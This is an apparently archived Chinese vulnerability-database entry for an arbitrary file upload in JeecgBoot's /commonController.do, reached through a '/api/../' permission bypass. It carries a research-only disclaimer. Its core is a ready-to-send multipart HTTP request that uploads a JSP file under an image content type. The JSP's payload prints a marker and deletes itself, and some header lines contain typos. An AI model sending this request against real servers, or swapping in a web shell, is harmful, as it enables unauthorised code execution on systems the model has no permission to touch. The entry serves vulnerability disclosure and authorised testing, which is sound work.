---
title: JeecgBoot /commonController.do 任意文件上传
cve: ''
severity: 严重
type: 文件上传
vendor: jeecg
product: Jeecg
published: '2024-04-08'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/dffbba6b-579d-4956-adc6-5fd13cb42d4c
biupoc_url: https://poc.biu.life/ti/0Aw0tAfjULYPRDjo3rl5ffMTzPN-sPnBADo7BRvqWZ0mdlUTbX-YU4XLAVXhheMd_QI94fPMmCeAh1bzyCpcFpafbvN_KnpBtc0
references: []
---

# JeecgBoot /commonController.do 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0Aw0tAfjULYPRDjo3rl5ffMTzPN-sPnBADo7BRvqWZ0mdlUTbX-YU4XLAVXhheMd_QI94fPMmCeAh1bzyCpcFpafbvN_KnpBtc0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：Jeecg
- **收录日期**：2024-04-08
- **PoC 状态**：Public

## 描述

其中JeecgBoot 存在权限绕过，利用权限绕过可以进行任意文件上传。

## PoC

```http
POST /api/../commonController.do?parserXml HTTP/1.1
Host: x.x.x.x
Accept-Encoding: gzip, deflate
Content-Length: 463
User-Agent: Mozilla/2.0 (compatible; MSIE 3.01; Windows 95
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarygcflwtei
Connection: close

------WebKitFormBoundarygcflwtei
Content-Disposition: form-data; "name="name"

zW9YCa.png
------WebKitFormBoundarygcflwtei
ontent-Disposition: form-data; name="documentTitle"

blank
------WebKitFormBoundarygcflwtei
Content-Disposition: form-data; name="file"; filename="zW9YCa.jsp"
Content-Type: image/png

<% out.println("HelloWorld");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
------WebKitFormBoundarygcflwtei--
```

独立文件：[`pocs/2024/2024_jeecgboot-commoncontroller-do-任意文件上传.http`](../../pocs/2024/2024_jeecgboot-commoncontroller-do-任意文件上传.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/dffbba6b-579d-4956-adc6-5fd13cb42d4c
- 无
